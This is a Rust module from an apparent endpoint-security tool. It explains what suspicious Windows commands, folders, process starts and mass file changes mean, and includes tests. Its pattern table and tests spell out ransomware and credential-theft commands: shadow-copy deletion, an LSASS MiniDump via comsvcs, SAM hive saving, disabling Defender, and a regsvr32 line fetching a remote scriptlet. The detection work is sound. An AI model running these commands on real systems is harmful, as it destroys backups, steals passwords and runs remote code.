//! What 403 knows about folders, commands and file changes.
//!
//! Small models read a command correctly but often don't know that attackers
//! use it. Each text here is fixed, so nothing that a program writes can get
//! into it. It says what something means, never what the verdict is.

use crate::{is_office_or_browser_image, process_file_name};

/// Label of every fact that comes from here.
pub const LABEL: &str = "What it means";

const MAX_COMMAND_NOTES: usize = 2;

/// Every piece has to be in the command. More telling ones come first.
const COMMANDS: &[(&[&str], &str)] = &[
    (
        &["vssadmin", "delete", "shadow", "/oldest"],
        OLDEST_COPY,
    ),
    (&["vssadmin", "delete", "shadow"], NO_COPIES),
    (&["shadowcopy", "delete"], NO_COPIES),
    (&["win32_shadowcopy", "delete"], NO_COPIES),
    (&["wbadmin", "delete"], NO_COPIES),
    (&["bcdedit", "recoveryenabled", "no"], NO_REPAIR),
    (&["bcdedit", "ignoreallfailures"], NO_REPAIR),
    (&["comsvcs", "minidump"], PASSWORDS),
    (&["comsvcs", "#24"], PASSWORDS),
    (&["lsass", "-ma"], PASSWORDS),
    (&["sekurlsa"], PASSWORDS),
    (&["reg", "save", r"hklm\sam"], PASSWORD_STORE),
    (&["reg", "save", r"hklm\security"], PASSWORD_STORE),
    (&["ntds.dit"], PASSWORD_STORE),
    (&["mshta", "http"], WEB_SCRIPT),
    (&["mshta", "script:"], WEB_SCRIPT),
    (&["rundll32", "javascript:"], WEB_SCRIPT),
    (&["regsvr32", "/i:http"], WEB_SCRIPT),
    (&["downloadstring", "http"], WEB_SCRIPT),
    (&["iex", "http"], WEB_SCRIPT),
    (&["invoke-expression", "http"], WEB_SCRIPT),
    (
        &["certutil", "urlcache"],
        "Uses a Windows tool for certificates to download a file. Attackers do this to get past filters. Normal programs download files themselves.",
    ),
    (&["set-mppreference", "-disable"], NO_GUARD),
    (&["set-mppreference", "-exclusion"], NO_GUARD),
    (&["add-mppreference", "-exclusion"], NO_GUARD),
    (&["disableantispyware"], NO_GUARD),
    (&["windefend", "stop"], NO_GUARD),
    (&["advfirewall", "state off"], NO_GUARD),
    (&["wevtutil", " cl ", "security"], NO_TRACES),
    (&["clear-eventlog", "security"], NO_TRACES),
    (
        &["printui.dll", "printuientry"],
        "Opens a printer window of Windows. Programs do this to print or to set up a printer.",
    ),
    (
        &["chrome-extension://", r"\\.\pipe\chrome.nativemessaging"],
        "This is how a browser starts the partner program of an extension, such as a password manager.",
    ),
];

const OLDEST_COPY: &str = "Deletes only the oldest restore copy of Windows. Backup programs do this to make room. Ransomware deletes all of them.";
const NO_COPIES: &str = "Deletes all restore copies of Windows, so that files can't be brought back. Ransomware does this right before it locks files. People and normal programs almost never do.";
const NO_REPAIR: &str = "Stops Windows from repairing itself after damage. Ransomware does this right before it locks files. Normal programs don't.";
const PASSWORDS: &str = "Copies the memory of a Windows program to a file. Attackers do this with the program that holds the sign-in passwords, to steal them. Normal programs don't use this command.";
const PASSWORD_STORE: &str = "Copies the part of Windows that stores the passwords of all accounts. Attackers do this to steal them. Normal programs don't.";
const WEB_SCRIPT: &str = "Runs code straight from the internet without saving it as a file first. Attackers do this so that nothing is left to scan.";
const NO_GUARD: &str = "Turns off a part of Windows' protection. Malware does this before it does harm. Normal programs don't need it.";
const NO_TRACES: &str = "Deletes the log in which Windows records sign-ins and changes. Attackers do this to hide what they did.";

fn plain(text: &str) -> String {
    text.chars()
        .filter(|ch| !matches!(ch, '"' | '\'' | '^' | '`'))
        .flat_map(char::to_lowercase)
        .collect::<String>()
        .replace('/', "\\")
}

/// Leaves out what `echo` only prints. Printed text that goes on to a file or
/// another program can still run, so that stays. Expects `plain` text.
fn without_printed(command: &str) -> String {
    let printed = |part: &str| {
        let words = part.rsplit_once(r"\c ").map_or(part, |(_, words)| words);
        words.trim_start().starts_with("echo ") && !part.contains(['|', '>'])
    };
    command
        .split('&')
        .filter(|part| !printed(part))
        .collect::<Vec<_>>()
        .join("&")
}

/// About a command, and the script inside it if there is one.
pub fn of_command(command: &str) -> Vec<&'static str> {
    let command = without_printed(&plain(command));
    let mut found: Vec<&'static str> = Vec::new();
    for (pieces, text) in COMMANDS {
        let known = found.contains(text) || *text == NO_COPIES && found.contains(&OLDEST_COPY);
        if !known && pieces.iter().all(|piece| command.contains(&plain(piece))) {
            found.push(text);
        }
    }
    found.truncate(MAX_COMMAND_NOTES);
    found
}

/// About the folder that a program runs from.
pub fn of_folder(path: &str) -> Option<&'static str> {
    let path = plain(path);
    let path = path.strip_prefix(r"\\?\").unwrap_or(&path);
    let below = path.get(2..)?;
    let within = |folder: &str| below.starts_with(folder);
    let has = |part: &str| below.contains(part);
    if has(r"\temp\") || within(r"\windows\tasks\") {
        return Some("A folder for temporary files. Any program can put a file there without asking. Installers run from it for a moment, and malware often does.");
    }
    if within(r"\users\public\") {
        return Some("A folder that every account can write to. Normal programs are almost never there. Malware often is.");
    }
    if within(r"\windows\") {
        return Some("The Windows folder. Only Windows or an administrator can put a program there, so the file itself is most likely real. What matters is the command and what started it.");
    }
    if within(r"\program files\") || within(r"\program files (x86)\") {
        return Some("The folder of installed programs. Only an administrator can put a program there, so malware needs that permission first.");
    }
    if has(r"\downloads\") || has(r"\desktop\") {
        return Some("A folder where people save downloads. A program here was not installed. It can be a wanted download or a trap.");
    }
    if has(r"\appdata\local\") {
        return Some("A folder of this person's own apps. Programs can be put there without asking. Many normal apps that update themselves live there, and so does some malware.");
    }
    if has(r"\appdata\roaming\") {
        return Some("A folder for the settings of apps. Few normal programs run from it. Malware often does, because it needs no permission.");
    }
    None
}

/// About a program and the one that started it. `parent` may say more than a name.
pub fn of_start(program: &str, parent: &str, signed: bool) -> Option<&'static str> {
    let name = plain(process_file_name(program));
    let parent = plain(parent);
    let first = parent.split_whitespace().next().unwrap_or("");
    let first = process_file_name(first);
    let tool =
        crate::is_lolbin_image(&name) || matches!(name.as_str(), "wmic.exe" | "bitsadmin.exe");
    let script = matches!(first, "wscript.exe" | "cscript.exe" | "mshta.exe");
    let mail = matches!(first, "outlook.exe" | "olk.exe" | "thunderbird.exe");
    if mail && !signed {
        Some("It was opened from an email and has no valid signature. Real invoices and letters are documents, not programs. This is how much malware arrives.")
    } else if is_office_or_browser_image(first) && tool && !BROWSERS.contains(&first) {
        Some("A document made an Office program start a system tool. Normal documents don't do that. It is a well-known way for an attack to begin.")
    } else if script && !signed {
        Some("A script started an unsigned program. Malware often arrives this way. Installed programs are normally started by the person or by Windows.")
    } else {
        None
    }
}

const BROWSERS: &[&str] = &[
    "chrome.exe",
    "msedge.exe",
    "firefox.exe",
    "brave.exe",
    "opera.exe",
    "iexplore.exe",
];

/// About many changed files. `randomness` goes from 0 to 8.
pub fn of_changes(path: &str, written: u32, renamed: u32, randomness: f32) -> Option<&'static str> {
    if written.max(renamed) < 20 || randomness < 7.0 {
        return None;
    }
    let installed = of_folder(path).is_some_and(|text| text.starts_with("The folder of installed"));
    let renames = u64::from(renamed) * 2 >= u64::from(written);
    Some(match (renames, installed) {
        (false, _) => "It wrote files with random-looking contents, but renamed few or none. Photos, videos, packed files and backups all look random. Ransomware nearly always renames the files that it locks.",
        (true, true) => "It wrote and renamed files with random-looking contents. An installed program does this when it downloads or syncs, because it saves under a temporary name first. Ransomware does it to a person's own files.",
        (true, false) => "It replaced the contents of files with random-looking data and renamed nearly all of them. This is what ransomware does to a person's files.",
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn commands_are_known_in_any_spelling() {
        for command in [
            "vssadmin delete shadows /all /quiet",
            r#"C:\Windows\System32\VSSADMIN.EXE De"le"te Sha^dows /All"#,
            "wmic shadowcopy delete",
        ] {
            assert_eq!(of_command(command), [NO_COPIES], "{command}");
        }
        let oldest = of_command("vssadmin delete shadows /for=C: /oldest");
        assert_eq!(oldest.len(), 1);
        assert!(oldest[0].contains("Backup programs"));
        assert_eq!(
            of_command(r"rundll32 comsvcs.dll, MiniDump 712 C:\l.dmp full"),
            [PASSWORDS]
        );
        assert_eq!(
            of_command(r"regsvr32 /s /i:http://x/f.sct scrobj.dll"),
            [WEB_SCRIPT]
        );
        for normal in [
            "",
            "notepad a.txt",
            "wevtutil cl Application",
            "vssadmin list shadows",
        ] {
            assert!(of_command(normal).is_empty(), "{normal}");
        }
    }

    #[test]
    fn printed_text_is_not_a_command() {
        let shown =
            r#""C:\Windows\System32\cmd.exe" /d /c "echo vssadmin delete shadows /all & ping x""#;
        assert!(of_command(shown).is_empty());
        for runs in [
            "cmd /c echo hello & vssadmin delete shadows /all",
            "cmd /c echo vssadmin delete shadows /all | cmd",
            "cmd /c echo vssadmin delete shadows /all > a.bat & a.bat",
        ] {
            assert_eq!(of_command(runs), [NO_COPIES], "{runs}");
        }
    }

    #[test]
    fn a_folder_is_judged_by_its_start() {
        let says = |path: &str| of_folder(path).unwrap_or("");
        assert!(says(r"C:\Program Files\7-Zip\7zG.exe").contains("installed programs"));
        assert!(says(r"C:\Users\a\Program Files\x.exe").is_empty());
        assert!(says(r"C:\Windows\System32\cmd.exe").contains("Windows folder"));
        assert!(says(r"C:\Windows\Temp\x.exe").contains("temporary"));
        assert!(says(r"C:\Users\a\AppData\Local\Temp\x.exe").contains("temporary"));
        assert!(says(r"C:\Users\a\AppData\Local\App\x.exe").contains("own apps"));
        assert_eq!(of_folder(r"\Device\HarddiskVolume3\x.exe"), None);
        assert_eq!(of_folder("é"), None);
    }

    #[test]
    fn the_start_and_the_changes_are_explained() {
        assert!(of_start(r"C:\Windows\System32\certutil.exe", "WINWORD.EXE", true).is_some());
        assert!(of_start("rundll32.exe", "msedge.exe", true).is_none());
        assert!(of_start("a.pdf.exe", "OUTLOOK.EXE", false).is_some());
        assert!(of_start("app.exe", "explorer.exe", false).is_none());
        let installed = r"C:\Program Files\App\app.exe";
        assert!(of_changes(installed, 400, 0, 7.9)
            .unwrap()
            .contains("Photos"));
        assert!(of_changes(installed, 400, 390, 7.9)
            .unwrap()
            .contains("installed"));
        let loose = of_changes(r"C:\Users\a\Downloads\x.exe", 400, 400, 7.9);
        assert!(loose.unwrap().contains("what ransomware does"));
        assert_eq!(of_changes(installed, 5, 5, 7.9), None);
        assert_eq!(of_changes(installed, 400, 400, 4.0), None);
    }
}
